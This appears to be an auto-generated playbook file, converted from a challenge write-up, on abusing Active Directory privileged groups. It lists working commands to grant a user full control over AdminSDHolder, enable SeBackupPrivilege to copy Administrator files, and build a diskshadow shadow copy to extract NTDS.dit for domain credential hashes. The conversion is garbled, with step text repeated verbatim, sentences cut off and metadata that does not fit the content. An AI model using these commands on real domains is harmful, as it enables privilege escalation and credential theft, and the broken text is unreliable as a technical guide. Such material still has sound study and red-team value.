---
id: challenge-privileged-groups-26e281
name: Privileged Groups
description: This group can modify DACLs on the domain object, potentially granting DCSync privileges. Techniques for privilege escalation exploiting this group are detailed in Exchange-AD-Privesc GitHub repo.
category: forensics
triggers: [privileged groups, log_analysis, unknown, privileged, groups]
tools: [file, responder]
artifacts: [.pdf]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-b6267b90d1b9
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Privileged Groups

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-b6267b90d1b9.json` (`TECH-AF41202A23F82BC2`)
**Source validation:** `imported`

## When to use

- Privileged Groups
- log_analysis
- Unknown

## Steps

### 1. Account Operators

This group is empowered to create accounts and groups that are not administrators on the domain. Additionally, it enables local login to the Domain Controller (DC). To identify the members of this group, the following command is executed: Adding new users is permitted, as well as local login to DC01.

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

### 2. AdminSDHolder group

The AdminSDHolder group's Access Control List (ACL) is crucial as it sets permissions for all "protected groups" within Active Directory, including high-privilege groups. This mechanism ensures the security of these groups by preventing unauthorized modifications. An attacker could exploit this by modifying the AdminSDHolder group's ACL, granting full permissions to a standard user. This would effectively give that user full control over all protected groups. If this user's permissions are alter

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

### 3. AD Recycle Bin

Membership in this group allows for the reading of deleted Active Directory objects, which can reveal sensitive information:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

### 4. Privilege Escalation

Using PsService or sc from Sysinternals, one can inspect and modify service permissions. The Server Operators group, for instance, has full control over certain services, allowing for the execution of arbitrary commands and privilege escalation: This command reveals that Server Operators have full access, enabling the manipulation of services for elevated privileges.

```bash
C:\> .\PsService.exe security AppReadiness
```

**Expected:** reveals that Server Operators have full access, enabling the manipulation of services for elevated privileges.

### 5. Backup Operators

Membership in the Backup Operators group provides access to the DC01 file system due to the SeBackup and SeRestore privileges. These privileges enable folder traversal, listing, and file copying capabilities, even without explicit permissions, using the FILE_FLAG_BACKUP_SEMANTICS flag. Utilizing specific scripts is necessary for this process. To list group members, execute:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### 6. Local Attack

To leverage these privileges locally, the following steps are employed: 1. Import necessary libraries: 2. Enable and verify SeBackupPrivilege: 3. Access and copy files from restricted directories, for instance:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

### 7. Local Attack (command 2)

To leverage these privileges locally, the following steps are employed: 1. Import necessary libraries: 2. Enable and verify SeBackupPrivilege: 3. Access and copy files from restricted directories, for instance:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

### 8. Local Attack (command 3)

To leverage these privileges locally, the following steps are employed: 1. Import necessary libraries: 2. Enable and verify SeBackupPrivilege: 3. Access and copy files from restricted directories, for instance:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### 9. Using diskshadow.exe

1. Create a shadow copy of the C drive: 2. Copy NTDS.dit from the shadow copy: Alternatively, use robocopy for file copying: 3. Extract SYSTEM and SAM for hash retrieval: 4. Retrieve all hashes from NTDS.dit:

```bash
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

### 10. Using diskshadow.exe (command 2)

1. Create a shadow copy of the C drive: 2. Copy NTDS.dit from the shadow copy: Alternatively, use robocopy for file copying: 3. Extract SYSTEM and SAM for hash retrieval: 4. Retrieve all hashes from NTDS.dit:

```bash
Copy-FileSeBackupPrivilege E:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

### 11. Using diskshadow.exe (command 3)

1. Create a shadow copy of the C drive: 2. Copy NTDS.dit from the shadow copy: Alternatively, use robocopy for file copying: 3. Extract SYSTEM and SAM for hash retrieval: 4. Retrieve all hashes from NTDS.dit:

```bash
robocopy /B F:\Windows\NTDS .\ntds ntds.dit
```

### 12. DnsAdmins

Members of the DnsAdmins group can exploit their privileges to load an arbitrary DLL with SYSTEM privileges on a DNS server, often hosted on Domain Controllers. This capability allows for significant exploitation potential. To list members of the DnsAdmins group, use:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

## Placeholders to review

`NTDS`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
